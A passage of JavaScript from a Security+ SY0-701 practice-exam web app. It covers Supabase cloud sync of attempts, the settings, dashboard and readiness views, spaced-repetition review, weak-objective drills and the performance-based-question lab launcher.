  if(!r||typeof r!=='object')return null;
  const key=String(r.client_key||''); if(!/^[A-Za-z0-9_.:-]{1,80}$/.test(key))return null;
  const at=Date.parse(r.at); if(!Number.isFinite(at))return null;
  const total=Math.round(+r.total); if(!(total>=1&&total<=200))return null;
  const items=(Array.isArray(r.items)?r.items.slice(0,200):[]).map(_cleanItem).filter(Boolean);
  return {mode:r.mode==='exam'?'exam':'study',track:r.track==='801'?'801':'701',at,total,
    correct:Math.max(0,Math.min(total,Math.round(+r.correct||0))),score:Math.max(0,Math.min(100,Math.round(+r.score||0))),
    dur:Math.max(0,Math.min(86400,Math.round(+r.duration||0))),items,
    variant:Number.isFinite(+r.variant)&&r.variant!==null?Math.max(0,Math.min(99,Math.round(+r.variant))):null,
    label:r.label?String(r.label).slice(0,120):null,key};
}
function _jwtRole(k){ try{ const p=k.split('.')[1]; return JSON.parse(atob(p.replace(/-/g,'+').replace(/_/g,'/'))).role||''; }catch(e){ return ''; } }
function _attemptRow(a){
  const total=Math.max(1,Math.min(200,Math.round(+a.total||0)));
  return {client_key:String(a.key).slice(0,80),mode:a.mode==='exam'?'exam':'study',track:a.track==='801'?'801':'701',
    variant:Number.isFinite(+a.variant)&&a.variant!==null?Math.round(+a.variant):null,label:a.label?String(a.label).slice(0,120):null,
    score:Math.max(0,Math.min(100,Math.round(+a.score||0))),correct:Math.max(0,Math.min(total,Math.round(+a.correct||0))),total,
    duration:Math.max(0,Math.min(86400,Math.round(+a.dur||0))),items:Array.isArray(a.items)?a.items.slice(0,200).map(_cleanItem).filter(Boolean):[],
    at:new Date(+a.at||Date.now()).toISOString()};
}
async function cloudSync(){
  if(typeof navigator!=='undefined'&&navigator.onLine===false){setCloudState('offline','Offline. Attempts are kept locally and sync when you reconnect.');return null;}
  if(_cloud.busy)return null;
  _cloud.busy=true;
  try{
    setCloudState('connecting','Syncing with Supabase…');
    const cfg=cloudCfg();
    const local=attemptsWithKeys().filter(a=>a&&a.total>0);
    for(let i=0;i<local.length;i+=50){
      await cloudRpc('sim_push',{p_key:cfg.syncKey,p_rows:local.slice(i,i+50).map(_attemptRow)});
    }
    const rows=await cloudRpc('sim_pull',{p_key:cfg.syncKey});
    const merged=new Map();
    local.forEach(a=>merged.set(a.key,a));
    (Array.isArray(rows)?rows:[]).slice(0,1000).forEach(raw=>{
      const r=_cleanRemoteRow(raw);
      if(!r||merged.has(r.key))return;
      merged.set(r.key,r);
    });
    const all=[...merged.values()].sort((x,y)=>x.at-y.at).slice(-200);
    _saveJson(ATTEMPTS_KEY,all);
    rebuildStatsFromAttempts(all);
    _cloud.syncedAt=Date.now();
    setCloudState('online',`Synced ${all.length} attempt${all.length===1?'':'s'} · ${(Array.isArray(rows)?rows:[]).length} stored in Supabase.`);
    const active=document.querySelector('.screen.active');
    if(active&&/screen-(dashboard|analytics|review)/.test(active.id)&&typeof route==='function')route();
    return all.length;
  } finally { _cloud.busy=false; }
}
async function cloudConnect(){
  const url=(($('cloud-url')&&$('cloud-url').value)||'').trim().replace(/\/+$/,'');
  const key=(($('cloud-key')&&$('cloud-key').value)||'').trim();
  const typed=(($('cloud-sync-key')&&$('cloud-sync-key').value)||'').trim();
  if(!/^https:\/\/[a-z0-9-]+\.supabase\.co$/i.test(url)){setCloudState('error','Enter the project URL, for example https://abcd.supabase.co');return;}
  if(key.length<20){setCloudState('error','Enter the publishable key (sb_publishable_…) or legacy anon key from Project Settings → API.');return;}
  if(/^sb_secret_/i.test(key)||/service_role/i.test(key)||(/^eyJ/.test(key)&&_jwtRole(key)!=='anon')){setCloudState('error','That is a secret key. Use the publishable or anon key; secret keys must never be put in a browser.');return;}
  if(typed&&!SYNC_KEY_RE.test(typed)){setCloudState('error','The sync key should be 40+ letters, digits, "-" or "_". Copy it exactly from your other device.');return;}
  const prev=_loadJson(CLOUD_KEY,null);
  const cfg={url,key,syncKey:typed||(prev&&prev.syncKey)||newSyncKey()};
  // Verify the project before saving anything.
  try{setCloudState('connecting','Checking the Supabase project…');await cloudRpc('sim_pull',{p_key:cfg.syncKey},cfg);}
  catch(e){setCloudState('error',(e&&e.message)||'Connection failed.');return;}
  saveCloudCfg(cfg);
  await cloudSyncNow();
  refreshSettingsUI();
}
async function cloudSyncNow(){
  if(!cloudCfg())return;
  try{await cloudSync();}
  catch(e){setCloudState('error',((e&&e.message)||'Sync failed.')+' Local data is unchanged.');}
  refreshSettingsUI();
}
function cloudDisconnect(){
  saveCloudCfg(null);
  setCloudState('local','Cloud sync turned off on this device. Local and cloud copies are unchanged; reconnect with the same sync key to resume.');
  refreshSettingsUI();
}
async function cloudForget(){
  const cfg=cloudCfg();if(!cfg)return;
  if(!confirm('Delete every attempt stored in Supabase for this sync key? Local history on this device is kept.'))return;
  try{const n=await cloudRpc('sim_forget',{p_key:cfg.syncKey});saveCloudCfg(null);setCloudState('local',`Deleted ${n} attempt${n===1?'':'s'} from Supabase and turned sync off.`);}
  catch(e){setCloudState('error',(e&&e.message)||'Delete failed.');}
  refreshSettingsUI();
}
function copySyncKey(){
  const cfg=cloudCfg();if(!cfg)return;
  const done=()=>setCloudState(_cloud.status,'Sync key copied. Paste it into Settings on your other device.');
  if(navigator.clipboard&&navigator.clipboard.writeText)navigator.clipboard.writeText(cfg.syncKey).then(done,()=>{});
  else{const t=$('cloud-sync-show');if(t){t.select();document.execCommand('copy');done();}}
}
window.addEventListener('online',()=>{if(cloudCfg())cloudSyncNow();});
function cloudStatusMarkup(){
  const cfg=cloudCfg();
  const st=_cloud.status;
  const label=st==='online'?'Connected':st==='connecting'?'Connecting':st==='error'?'Error':st==='configured'?'Configured':'Local only';
  return `<div class="cloud-state${st==='online'?' online':st==='error'?' error':''}" id="cloud-state">${label}</div>
  ${cfg?`<span class="cloud-note" style="margin:0">${esc(cfg.url.replace(/^https:\/\//,''))}${_cloud.syncedAt?` · ${new Date(_cloud.syncedAt).toLocaleTimeString()}`:''}</span>`:''}
  <div class="cloud-note" id="cloud-msg">${esc(_cloud.message)}</div>`;
}
function exportProgress(){
  const data={exportedAt:new Date().toISOString(),attempts:_loadJson(ATTEMPTS_KEY,[]),stats:_loadJson(STATS_KEY,{})};
  const blob=new Blob([JSON.stringify(data,null,2)],{type:'application/json'});
  const a=document.createElement('a');
  a.href=URL.createObjectURL(blob);
  a.download='sy0-701-progress-'+_dayKey(Date.now())+'.json';
  document.body.appendChild(a);a.click();a.remove();
  setTimeout(()=>URL.revokeObjectURL(a.href),1000);
}

function renderSettings(){
  const stats=_loadJson(STATS_KEY,{});
  const attempts=_loadJson(ATTEMPTS_KEY,[]);
  const t=document.documentElement.dataset.theme||'amoled';
  const cfg=cloudCfg();
  return `
  <div class="panel">
    <h3>Appearance</h3>
    <div class="themeset">
      ${[['amoled','Black','linear-gradient(90deg,#000 62%,#151517 62%)'],['slate','Graphite','linear-gradient(90deg,#111214 62%,#1f2024 62%)'],['light','Paper','linear-gradient(90deg,#f5f4f0 62%,#ffffff 62%)']]
        .map(([id,name,prev])=>`<button class="theme-card ${t===id?'selected':''}" data-themeopt="${id}" data-on-click="setTheme('${id}')"><div class="theme-prev" style="background:${prev}"></div><div class="theme-name">${name}</div></button>`).join('')}
    </div>
  </div>
  <div class="panel">
    <h3>Exam behaviour</h3>
    <div class="field-row"><span>Timer turns amber at</span><select data-on-change="setPref('amber',this.value)" aria-label="Amber warning">${[10,15,20,30].map(m=>`<option value="${m*60}" ${PREFS.amber===m*60?'selected':''}>${m} minutes</option>`).join('')}</select></div>
    <div class="field-row"><span>Timer turns red at</span><select data-on-change="setPref('red',this.value)" aria-label="Red warning">${[1,3,5].map(m=>`<option value="${m*60}" ${PREFS.red===m*60?'selected':''}>${m} minutes</option>`).join('')}</select></div>
    <div class="field-row"><span>Exam layout<br><small style="color:var(--text-dim)">Compact keeps only the question, timer and Prev/Flag/Next; the rest moves into the menu</small></span><select data-on-change="setExamLayout(this.value)" aria-label="Exam layout"><option value="auto" ${(PREFS.examLayout||'auto')==='auto'?'selected':''}>Auto (compact on phones)</option><option value="compact" ${PREFS.examLayout==='compact'?'selected':''}>Compact</option><option value="full" ${PREFS.examLayout==='full'?'selected':''}>Full</option></select></div>
    <div class="field-row"><span>Show domain &amp; objective during exams<br><small style="color:var(--text-dim)">The real exam does not show them; study mode and review always do</small></span><select data-on-change="setPrefBool('examMeta',this.value);applyExamLayout()" aria-label="Show domain during exams"><option value="false" ${PREFS.examMeta?'':'selected'}>Off</option><option value="true" ${PREFS.examMeta?'selected':''}>On</option></select></div>
    <div class="field-row"><span>PBQ placement in exams<br><small style="color:var(--text-dim)">Most candidates report PBQs at the start of the real exam</small></span><select data-on-change="setPrefBool('pbqFirst',this.value)" aria-label="PBQ placement"><option value="true" ${PREFS.pbqFirst!==false?'selected':''}>At the start</option><option value="false" ${PREFS.pbqFirst===false?'selected':''}>Spread through the exam</option></select></div>
    <div class="field-row"><span>Auto-advance after answering</span><select data-on-change="setPrefBool('autoAdvance',this.value)" aria-label="Auto-advance"><option value="true" ${PREFS.autoAdvance===true?'selected':''}>On</option><option value="false" ${PREFS.autoAdvance===true?'':'selected'}>Off</option></select></div>
    <div class="field-row"><span>Notice when the window loses focus</span><select data-on-change="setPrefBool('focusNotice',this.value)" aria-label="Focus notice"><option value="true" ${PREFS.focusNotice?'selected':''}>On</option><option value="false" ${PREFS.focusNotice?'':'selected'}>Off</option></select></div>
  </div>
  <div class="panel">
    <h3>Cloud sync · Supabase</h3>
    ${cfg?`
    <div class="cloud-row"><span class="cloud-note" style="margin:0">Project <b>${esc(cfg.url.replace(/^https:\/\//,''))}</b></span></div>
    <label class="cloud-note" for="cloud-sync-show" style="display:block;margin-top:12px">Your sync key. Enter it on another device to share this history; keep it private like a password.</label>
    <div class="cloud-row" style="margin-top:6px">
      <input class="cloud-input" id="cloud-sync-show" type="password" readonly value="${esc(cfg.syncKey)}" aria-label="Sync key" data-on-focus="revealField(this)" data-on-blur="maskField(this)">
      <button class="btn-secondary" data-on-click="copySyncKey()">Copy</button>
    </div>
    <div class="cloud-row" style="margin-top:12px">
      <button class="btn-primary" data-on-click="cloudSyncNow()">Sync now</button>
      <button class="btn-secondary" data-on-click="cloudDisconnect()">Turn off on this device</button>
      <button class="btn-danger-ghost" data-on-click="cloudForget()">Delete cloud copy</button>
    </div>`:`
    <div class="cloud-row">
      <input class="cloud-input" id="cloud-url" placeholder="https://your-project.supabase.co" aria-label="Supabase project URL" autocomplete="off" spellcheck="false">
      <input class="cloud-input" id="cloud-key" placeholder="Publishable key (sb_publishable_…) or anon key" aria-label="Supabase publishable key" autocomplete="off" spellcheck="false">
    </div>
    <div class="cloud-row" style="margin-top:10px">
      <input class="cloud-input" id="cloud-sync-key" placeholder="Sync key from another device (leave blank on your first device)" aria-label="Existing sync key" autocomplete="off" spellcheck="false">
    </div>
    <div class="cloud-row" style="margin-top:10px">
      <button class="btn-primary" data-on-click="cloudConnect()">Connect</button>
    </div>`}
    <div style="margin-top:10px">${cloudStatusMarkup()}</div>
    <div class="cloud-note">Optional. History always stays on this device; Supabase keeps a copy so it survives cleared browsers and follows you across devices. One-time setup: run <code>supabase/schema.sql</code> in your project's SQL editor, then paste the project URL and publishable key here. No Supabase sign-in is used.</div>
  </div>
  <div class="panel">
    <h3>Data</h3>
    <div class="field-row"><span>${attempts.length} attempts · ${Object.keys(stats).length} tracked questions</span>
      <div style="display:flex;gap:8px;flex-wrap:wrap">
        <button class="btn-secondary" data-on-click="exportProgress()">Export JSON</button>
        <button class="btn-danger-ghost" data-on-click="eraseHistory()">Reset data</button>
      </div>
    </div>
  </div>`;
}
let _settingsCtx=null;
function settingsBoardMarkup(eyebrow,sub){
  return`<div class="tab-head"><div class="tab-eyebrow">${eyebrow}</div><h1 class="tab-title" tabindex="-1">Settings</h1><div class="tab-sub">${sub}</div></div>
  ${renderSettings()}`;
}
function renderSettingsPage(){
  $('settings-root').innerHTML=settingsBoardMarkup('Settings','Appearance, exam behaviour, cloud sync and stored data. Settings are also reachable mid-exam from the top bar; the exam pauses while they are open.');
}

function snapBanner(){
  if(!hasExamSnapshot())return'';
  const d=_loadJson(SNAP_KEY,null);
  if(!d||!Array.isArray(d.questions)||!d.questions.length)return'';
  const ans=Object.keys(d.answers||{}).length;
  return`<div class="panel" style="border-color:var(--accent)">
  <h3>Resume in progress</h3>
  <div style="display:flex;gap:12px;align-items:center;flex-wrap:wrap">
    <div style="flex:1;min-width:240px"><b>Unfinished ${d.mode==='exam'?'exam':'session'}</b>
    <div style="font-size:12px;color:var(--text-muted);margin-top:3px">${ans} of ${d.questions.length} answered${d.timeRemaining?` &middot; ${fmtClock(d.timeRemaining)} left`:''}</div></div>
    <button class="chip selected" data-on-click="resumeAttemptNow()">Resume attempt</button>
    <button class="chip" data-on-click="discardAttemptNow()">Discard</button>
  </div></div>`;
}
function resumeAttemptNow(){
  if(!resumeExamFromSnapshot()){discardExamSnapshot();renderDashboard();}
}
function discardAttemptNow(){discardExamSnapshot();renderDashboard();}

// ---------- DASHBOARD: countdown, readiness, one next step ----------
function setExamDate(v){ PREFS.examDate=/^\d{4}-\d{2}-\d{2}$/.test(v||'')?v:''; savePrefs(); renderDashboard(); }
function _daysToExam(){
  if(!PREFS.examDate)return null;
  const [y,m,d]=PREFS.examDate.split('-').map(Number); const t=new Date(y,m-1,d); const n=new Date(); n.setHours(0,0,0,0);
  return Math.round((t-n)/DAY_MS);
}
function _fullForms(){ return _loadJson(ATTEMPTS_KEY,[]).filter(a=>a.mode==='exam'&&a.total===90&&a.track!=='801'); }
function nextBestAction(){
  if(hasExamSnapshot())return null; // the resume banner takes the slot
  const attempts=_loadJson(ATTEMPTS_KEY,[]), forms=_fullForms(), due=dueReviewIds();
  const last=attempts[attempts.length-1];
  const seen=new Set(forms.map(a=>a.variant));
  const nextForm=EXAM_VARIANTS.find(v=>!seen.has(v.id))||EXAM_VARIANTS.slice().sort((x,y)=>{
    const lx=Math.max(0,...forms.filter(a=>a.variant===x.id).map(a=>a.at)),ly=Math.max(0,...forms.filter(a=>a.variant===y.id).map(a=>a.at));return lx-ly;})[0];
  const formAct={title:`Sit ${nextForm.label}`,why:forms.length?`${nextForm.label} is the form you have gone longest without. Timed, 90 questions.`:'A first full form gives you a baseline score and shows which objectives need work.',
    btn:'Start '+nextForm.label,act:`launchSession(${JSON.stringify({mode:'exam',variant:nextForm.id,label:nextForm.label})})`};
  if(!attempts.length)return formAct;
  if(due.length>=5)return {title:`Review ${Math.min(25,due.length)} due question${due.length===1?'':'s'}`,why:'Questions you missed are back on schedule (1, 3 and 7 days later). Clearing them is the fastest way to stop repeat misses.',btn:'Start review',act:'launchDueReview()'};
  const weak=weakObjectives(3);
  if(last&&last.mode==='exam'&&weak.length)return {title:'Drill your weakest objectives',why:`${weak.map(w=>w.o).join(', ')} are your lowest-scoring objectives across recent sessions.`,btn:'Start weak-spot drill',act:'launchWeakSpot()'};
  if(due.length)return {title:`Review ${due.length} due question${due.length===1?'':'s'}`,why:'A short review of questions you missed before.',btn:'Start review',act:'launchDueReview()'};
  return formAct;
}
function _readinessSvg(forms){
  const pts=forms.slice(-5).map(a=>calcScaledScore(a.score));
  const lo=Math.max(100,Math.floor((Math.min(...pts,700)-40)/50)*50), hi=Math.min(900,Math.ceil((Math.max(...pts,800)+30)/50)*50);
  const W=280,H=110,P=12, y=v=>H-P-(Math.max(lo,Math.min(hi,v))-lo)/(hi-lo)*(H-2*P);
  const x=i=>pts.length===1?W/2:P+6+i*(W-2*P-12)/(pts.length-1);
  const line=pts.map((v,i)=>`${i?'L':'M'}${x(i).toFixed(1)} ${y(v).toFixed(1)}`).join(' ');
  return `<svg class="ready-svg" viewBox="0 0 ${W} ${H}" role="img" aria-label="Last ${pts.length} full-form scores: ${pts.join(', ')}">
    <line x1="${P}" x2="${W-P}" y1="${y(750)}" y2="${y(750)}" class="ready-pass"/>
    <text x="${P}" y="${y(750)-5}" class="ready-pass-l">pass 750</text>
    ${pts.length>1?`<path d="${line}" class="ready-line"/>`:''}
    ${pts.map((v,i)=>`<circle cx="${x(i)}" cy="${y(v)}" r="3.5" class="ready-dot${v>=750?' ok':''}"><title>${v}</title></circle>
      <text x="${x(i)}" y="${y(v)+(v>=750?-9:16)}" text-anchor="${pts.length>1&&i===pts.length-1?'end':pts.length>1&&i===0?'start':'middle'}" class="ready-val">${v}</text>`).join('')}
  </svg>`;
}
function renderDashboard(){
  const forms=_fullForms(), attempts=_loadJson(ATTEMPTS_KEY,[]);
  const days=_daysToExam();
  const recent=forms.slice(-3).map(a=>calcScaledScore(a.score));
  const projected=recent.length?Math.round(recent.reduce((t,v)=>t+v,0)/recent.length):null;
  const nba=nextBestAction();
  const due=dueReviewIds().length;
  const countdown=days===null?`<label class="dash-date">Exam date <input type="date" aria-label="Exam date" data-on-change="setExamDate(this.value)"></label>`
    :`<div class="dash-count"><span>${esc(new Date(PREFS.examDate+'T12:00').toLocaleDateString(undefined,{weekday:'short',day:'numeric',month:'short'}))}</span>
       <button class="link-btn" data-on-click="setExamDate('')">Change date</button></div>`;
  $('dashboard-root').innerHTML=`
  <div class="dash-head">
    <div><div class="tab-eyebrow">Security+ SY0-701</div><h1 class="dash-title" tabindex="-1">${days===null?'Exam prep':days>0?`${days} day${days===1?'':'s'} out`:days===0?'Exam day':'Exam done'}</h1></div>
    ${countdown}
  </div>
  ${snapBanner()}
  ${nba?`<section class="next-card" aria-labelledby="next-h">
    <div class="next-k">Next step</div>
    <h2 id="next-h">${esc(nba.title)}</h2>
    <p>${esc(nba.why)}</p>
    <button class="btn-solid" data-on-click='${nba.act.replace(/'/g,"&#39;")}'>${esc(nba.btn)}</button>
  </section>`:''}
  <section class="dash-ready" aria-labelledby="ready-h">
    <div class="dash-ready-text">
      <h2 id="ready-h" class="panel-k">Readiness</h2>
      ${projected===null?`<p class="dash-muted">Sit a full 90-question form to get a reading.</p>`
        :`<div class="dash-score ${projected>=750?'ok':'low'}">${projected}<small>/900</small></div>
          <p class="dash-muted">Average of your last ${recent.length} full form${recent.length===1?'':'s'}. ${projected>=790?'Comfortably above the 750 pass mark.':projected>=750?'Just above the pass mark, so keep the margin growing.':`${750-projected} points below the pass mark.`}</p>`}
    </div>
    ${forms.length?_readinessSvg(forms):''}
  </section>
  <nav class="dash-links" aria-label="Other practice">
    <button data-on-click="go('#/exam')">Exam forms</button>
    <button data-on-click="launchSession({mode:'study',count:20,timeLimit:1200,explain:false})">20-question drill</button>
    <button data-on-click="go('#/lab')">PBQ lab</button>
    <button data-on-click="launchDueReview()" ${due?'':'disabled'}>Review due${due?` · ${due}`:''}</button>
    <button data-on-click="go('#/ref')">Cram sheet</button>
  </nav>`;
}

const EXAM_SETS=[
  {name:'Full Exam A',n:'90',meta:`90 min · ${EXAM_PBQ_DISTRIBUTION[0]} PBQs`,group:'full',cfg:{mode:'exam',variant:1,label:'Full Exam A'}},
  {name:'Full Exam B',n:'90',meta:`90 min · ${EXAM_PBQ_DISTRIBUTION[1]} PBQs`,group:'full',cfg:{mode:'exam',variant:2,label:'Full Exam B'}},
  {name:'Full Exam C',n:'90',meta:`90 min · ${EXAM_PBQ_DISTRIBUTION[2]} PBQs`,group:'full',cfg:{mode:'exam',variant:3,label:'Full Exam C'}},
  {name:'Full Exam D',n:'90',meta:`90 min · ${EXAM_PBQ_DISTRIBUTION[3]} PBQs`,group:'full',cfg:{mode:'exam',variant:4,label:'Full Exam D'}},
  {name:'Full Exam E',n:'90',meta:`90 min · ${EXAM_PBQ_DISTRIBUTION[4]} PBQs`,group:'full',cfg:{mode:'exam',variant:5,label:'Full Exam E'}},
  {name:'Balanced 65',n:'65',meta:'65 min · mixed domains',group:'drill',cfg:{mode:'study',count:65,timeLimit:3900,explain:false}},
  {name:'Balanced 45',n:'45',meta:'45 min · mixed domains',group:'drill',cfg:{mode:'study',count:45,timeLimit:2700,explain:false}},
  {name:'Balanced 30',n:'30',meta:'30 min · mixed domains',group:'drill',cfg:{mode:'study',count:30,timeLimit:1800,explain:false}},
  {name:'Balanced 20',n:'20',meta:'20 min · mixed domains',group:'drill',cfg:{mode:'study',count:20,timeLimit:1200,explain:false}},
  {name:'Balanced 10',n:'10',meta:'10 min · mixed domains',group:'drill',cfg:{mode:'study',count:10,timeLimit:600,explain:false}},
];
function _setCard(s){
  const action=s.href?`go('${s.href}')`:`launchSession(${JSON.stringify(s.cfg)})`;
  return`<button class="set-card ${s.group==='full'?'exam-set':''}" data-on-click="${action.replace(/"/g,'&quot;')}">
      <div class="k">${s.name}</div><div class="n">${s.n} <em>questions</em></div><div class="d">${s.meta}</div>
    </button>`;
}
function renderSets(){
  const full=EXAM_SETS.filter(s=>s.group==='full');
  const drills=EXAM_SETS.filter(s=>s.group==='drill');
  $('sets-root').innerHTML=`
  <div class="tab-head"><div class="tab-eyebrow">Exams</div><h1 class="tab-title" tabindex="-1">Exam Forms</h1>
  <div class="tab-sub">Five full-length forms, each scored pass/fail against the SY0-701 blueprint. Every form draws a unique PBQ set (placed at the start by default, configurable in Settings), with no cross-form duplication. Drills are timed and balanced. The domain exams isolate one objective area: each domain has three disjoint 30-question sets (27 MCQs plus 3 PBQs) drawn from a 90-item pool, so all three can be taken back to back without repeats.</div></div>
  <h3 class="section-label">Full-length · 90 questions · 90 minutes</h3>
  <div class="set-grid">${full.map(_setCard).join('')}</div>
  <h3 class="section-label">Experimental</h3>
  <div class="set-grid">
    <button class="set-card" data-on-click="go('#/sy801')">
      <div class="k">SY0-801 Preview <span class="exp-pill">Exp</span></div><div class="n">90 <em>questions</em></div>
      <div class="d">V8 objectives · 16/24/19/27/14 · AI objective 2.6</div>
    </button>
  </div>
  <h3 class="section-label">Timed drills</h3>
  <div class="set-grid">${drills.map(_setCard).join('')}</div>
  <h3 class="section-label">By domain · 3 exams per domain · 30 questions each</h3>
  ${domainExamSections()}
  <div class="panel" style="margin-top:22px"><h3>Recent attempts</h3>${attemptRowsHtml(6)}</div>`;
}

const STUDY_MODES=[
  {name:'Tutor',icon:'i-study',d:'20 questions, untimed. Explanations shown after each answer.',cfg:{mode:'study',count:20,explain:true}},
  {name:'Speed sprint',icon:'i-clock',d:'50 questions in 25 minutes. No explanations until the end.',cfg:{mode:'study',count:50,timeLimit:1500,explain:false}},
  {name:'Mixed MCQ + PBQ',icon:'i-grid',d:'25 questions including 4 performance-based scenarios.',cfg:{mode:'study',count:25,pbqCount:4}},
  {name:'Weakest 20',icon:'i-target',d:'Pulled from the questions you miss most often.',cfg:{mode:'study',count:20,explain:true}},
];
function weakestTwenty(){
  const stats=_loadJson(STATS_KEY,{}),idx=_qIndex();
  const scored=Object.entries(stats).filter(([id])=>idx[id]).map(([id,st])=>({id,r:st.w/st.a+(st.last?0:0.2),a:st.a}));
  scored.sort((x,y)=>y.r-x.r||y.a-x.a);
  let ids=scored.slice(0,20).map(x=>x.id);
  if(ids.length<15){[...SEED_QUESTIONS].sort(()=>Math.random()-0.5).forEach(q=>{if(ids.length<20&&!ids.includes(q.id))ids.push(q.id);});}
  return ids;
}
// ---------- LEARNING ENGINE: objective accuracy, weak-spot drills, spaced review ----------
// Everything is derived from the attempt history, so it follows cloud sync for free.
const DAY_MS=86400000;
const SRS_STEPS=[1,3,7];            // days until the next review after a miss, then after each correct review
function _attemptsAsc(){ return _loadJson(ATTEMPTS_KEY,[]).filter(a=>a&&Array.isArray(a.items)).sort((x,y)=>x.at-y.at); }
function _is701(id){ const q=_qIndex()[id]; return !!q && q.exam!=='801' && String(id).indexOf('sy801-')!==0; }
function srsState(now){
  const st={};
  _attemptsAsc().forEach(a=>a.items.forEach(it=>{
    if(!_is701(it.id))return;
    const cur=st[it.id];
    if(!it.ok){ st[it.id]={box:0,due:a.at+SRS_STEPS[0]*DAY_MS,last:a.at}; return; }
    if(cur&&a.at>=cur.due-12*3600000){ const box=cur.box+1;
      if(box>=SRS_STEPS.length)delete st[it.id]; else st[it.id]={box,due:a.at+SRS_STEPS[box]*DAY_MS,last:a.at}; }
  }));
  return st;
}
function dueReviewIds(now){
  now=now||Date.now(); const st=srsState(now);
  return Object.keys(st).filter(id=>st[id].due<=now).sort((x,y)=>st[x].due-st[y].due);
}
function launchDueReview(){
  const ids=dueReviewIds().slice(0,25);
  if(!ids.length)return;
  launchSession({mode:'study',count:ids.length,explain:true,label:'Spaced review',launchOpts:{mcq:false,pbq:false,explicitIds:ids}});
}
// Per-objective accuracy over the last N attempts (SY0-701 only).
function objectiveStats(lastN){
  const idx=_qIndex(), by={};
  _attemptsAsc().slice(-(lastN||40)).forEach(a=>{ if(a.track==='801')return;
    a.items.forEach(it=>{ const q=idx[it.id]; const o=it.obj||(q&&q.obj); if(!o||!OBJ701[o])return;
      const r=by[o]||(by[o]={n:0,ok:0}); r.n++; if(it.ok)r.ok++; }); });
  return by;
}
function weakObjectives(k){
  const by=objectiveStats();
  // smoothed accuracy so one lucky answer does not hide a weak objective
  const rank=Object.keys(OBJ701).map(o=>{const r=by[o]||{n:0,ok:0};return {o,n:r.n,acc:r.n?r.ok/r.n:null,score:(r.ok+1)/(r.n+2)};})
    .filter(x=>x.n>=2&&x.acc<0.8).sort((a,b)=>a.score-b.score||b.n-a.n);
  return rank.slice(0,k||6);
}
function launchWeakSpot(){
  let objs=(S.lastMissedObjs&&S.lastMissedObjs.length&&S.examTrack!=='801')?S.lastMissedObjs.slice(0,8):weakObjectives(6).map(x=>x.o);
  if(!objs.length){ launchSession({mode:'study',count:20,timeLimit:1200,explain:true,label:'Mixed drill'}); return; }
  const stats=_loadJson(STATS_KEY,{});
  const pool=SEED_QUESTIONS.filter(q=>objs.includes(q.obj));
  // missed-before first, then unseen, then the rest; spread evenly across the chosen objectives
  const pri=q=>{const st=stats[q.id];return st?(st.last?2:0):1;};
  const per={}; objs.forEach(o=>per[o]=shuffle(pool.filter(q=>q.obj===o)).sort((a,b)=>pri(a)-pri(b)));
  const ids=[]; let round=0;
  while(ids.length<25&&objs.some(o=>per[o].length>round)){ objs.forEach(o=>{ const q=per[o][round]; if(q&&ids.length<25)ids.push(q.id); }); round++; }
  exitReviewModeIfAny();
  launchSession({mode:'study',count:ids.length,timeLimit:ids.length*72,explain:true,label:'Weak-spot drill',
    launchOpts:{mcq:false,pbq:false,explicitIds:shuffle(ids)}});
}
function exitReviewModeIfAny(){ if(S.reviewMode&&typeof exitReviewMode==='function')exitReviewMode(); }

function renderStudy(){
  $('study-root').innerHTML=`
  <div class="tab-head"><div class="tab-eyebrow">Study</div><h1 class="tab-title" tabindex="-1">Study Modes</h1>
  <div class="tab-sub">Untimed practice with explanations, or timed rehearsal without feedback. Every answer updates your review queue and analytics.</div></div>
  <div class="quick-grid">${STUDY_MODES.map((m,i)=>`
    <button class="quick-card" data-on-click='${i===3?`retestIds(weakestTwenty())`:`launchSession(${JSON.stringify(m.cfg)})`}'>
      <b><svg class="ico"><use href="#${m.icon}"/></svg>${m.name}</b><span>${m.d}</span>
    </button>`).join('')}
    <button class="quick-card" data-on-click='retestIds(missedLastTime())'><b><svg class="ico"><use href="#i-review"/></svg>Retest misses</b><span>Every question missed in your most recent session.</span></button>
  </div>`;
}

function pbqFamilies(){
  const fams=[
    ['pbq-firewall','Firewall rules','i-shield'],
    ['pbq-log','Log analysis','i-file'],
    ['pbq-sequence','Process sequencing','i-list-check'],
    ['pbq-placement','Network placement','i-grid'],
    ['pbq-compliance','Compliance matching','i-check'],
    ['pbq-vulnscan','Vulnerability triage','i-alert'],
    ['pbq-crypto','Cryptography & PKI','i-target'],
    ['pbq-terminal','Terminal forensics','i-terminal'],
    ['pbq-packet','Packet analysis','i-network'],
  ];
  return fams.map(([type,name,icon])=>{
    const seeds=PBQ_SEEDS.filter(q=>q.type===type);
    return{name,icon,type,n:seeds.length,ids:seeds.map(q=>q.id)};
  }).filter(f=>f.n>0);
}
function launchPbqFamily(f){
  if(!f||!f.type) return;
  let ids;
  if(f.type==='mixed'){
    const seen=new Set();
    ids=[];
    pbqFamilies().forEach(fam=>{ if(!seen.has(fam.type)){ seen.add(fam.type); const first=PBQ_SEEDS.find(q=>q.type===fam.type); if(first) ids.push(first.id); } });
  } else {
    ids=PBQ_SEEDS.filter(q=>q.type===f.type).map(q=>q.id);
  }
  if(!ids.length) return;
  launchSession({mode:'study',count:ids.length,explain:true,launchOpts:{mcq:false,pbq:false,explicitIds:ids}});
}
function renderLab(){
  const fams=pbqFamilies();
  const total=fams.reduce((t,f)=>t+f.n,0);
  $('lab-root').innerHTML=`
  <div class="tab-head"><div class="tab-eyebrow">PBQ Lab</div><h1 class="tab-title" tabindex="-1">Performance-Based Questions</h1>
  <div class="tab-sub">${fams.length} scenario families · ${total} interactive PBQs. Untimed, with model solutions on every item.</div></div>
  <div class="quick-grid">
    <button class="quick-card" data-on-click="launchPbqFamily({type:'mixed',name:'Mixed PBQ Lab'})">
      <b><svg class="ico"><use href="#i-lab"/></svg>Mixed PBQ Lab</b><span>One scenario from each family · untimed</span>
    </button>
    ${fams.map(f=>`
    <button class="quick-card" data-on-click='launchPbqFamily(${JSON.stringify({name:f.name,type:f.type})})'>
      <b><svg class="ico"><use href="#${f.icon}"/></svg>${f.name}</b><span>${f.n} scenario${f.n>1?'s':''} · untimed</span>
    </button>`).join('')}</div>`;
}

function attemptRowsHtml(n){
  const attempts=_loadJson(ATTEMPTS_KEY,[]).slice(-n).reverse();
  if(!attempts.length)return'<div style="color:var(--text-dim);font-size:12px">No attempts recorded yet.</div>';
  return`<div class="row-list">${attempts.map(a=>{
    const label=a.label||(a.mode==='exam'?'Full exam':'Drill');
    const d=new Date(a.at);
    const date=d.toLocaleDateString(undefined,{month:'short',day:'numeric'})+' '+d.toLocaleTimeString(undefined,{hour:'2-digit',minute:'2-digit'});
